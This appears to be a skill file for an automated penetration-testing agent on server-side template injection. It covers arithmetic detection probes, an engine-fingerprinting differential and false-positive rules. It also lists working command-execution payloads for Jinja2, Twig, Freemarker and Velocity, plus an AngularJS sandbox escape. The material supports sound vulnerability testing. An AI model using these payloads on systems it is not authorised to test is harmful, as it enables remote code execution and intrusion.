---
name: ssti-payloads
description: Concrete server-side template injection payloads by engine (Jinja2, Twig, Freemarker, ERB, Velocity), with the arithmetic probe and the template_injection oracle
---

# Server-Side Template Injection — Payload Arsenal

Confirm with the `template_injection` oracle: it sends an arithmetic expression the TEMPLATE engine would
evaluate (e.g. `{{7*7}}` → `49`) and a control that is not template syntax, and confirms only when the
evaluated result appears and the control's literal does not. `49` proving evaluation is the whole game;
RCE escalation is for after confirmation, never the proof itself.

## Key Vulnerabilities

### Engine-detection arithmetic probe (send first)
- `{{7*7}}` → `49` (Jinja2, Twig, Nunjucks) ; `${7*7}` → `49` (Freemarker, JSP EL, Thymeleaf)
- `<%= 7*7 %>` → `49` (ERB) ; `#{7*7}` (Ruby/Slim) ; `{7*7}` (some) ; `@(7*7)` (Razor)
- Distinguish from plain XSS: `{{7*'7'}}` → `7777777` in Jinja2 but `49` in Twig — the differ tells the engine

### Known-engine escalation (only after `49` confirms)
- Jinja2: `{{config}}` , `{{self.__init__.__globals__}}` , `{{cycler.__init__.__globals__.os.popen('id').read()}}`
- Twig: `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`
- Freemarker: `${"freemarker.template.utility.Execute"?new()("id")}`
- Velocity: `#set($e="e")$e.getClass().forName("java.lang.Runtime")...`

### Client-side template engines (reflected into a browser framework)
- AngularJS sandbox escapes: `{{constructor.constructor('alert(1)')()}}` — overlaps with the xss skill

## Testing Methodology

1. Send the arithmetic probe for each syntax family (`{{7*7}}`, `${7*7}`, `<%= 7*7 %>`) and watch for the
   PRODUCT, not the literal. Run `run_oracle` → `template_injection`; it confirms on the evaluated result.
2. Use the `{{7*'7'}}` differential to name the engine before reaching for engine-specific gadgets.
3. Only after `49` is confirmed, escalate to the engine's object-access payload to show impact — the finding
   is already proven by evaluation; escalation only rates it.
4. Keep escalation non-destructive (`id`, read a config), never a write or a destructive command.

## Validation

The `template_injection` oracle confirms when the template engine EVALUATES the arithmetic probe (`{{7*7}}`->`49`) and a non-template control stays literal. The evaluated product is the proof; an object-access gadget only rates impact after that.

## False Positives

- `7*7` reflected LITERALLY (`7*7`, not `49`) means no evaluation — reflected XSS at most, not SSTI.
- A client-side framework evaluating `{{7*7}}` in the BROWSER is XSS/DOM, judged under the xss skill, not server-side SSTI.
- A math result that could come from the app's own logic (a quantity field that multiplies) is not proof — use an unusual constant like `7*7` the app would never compute itself.
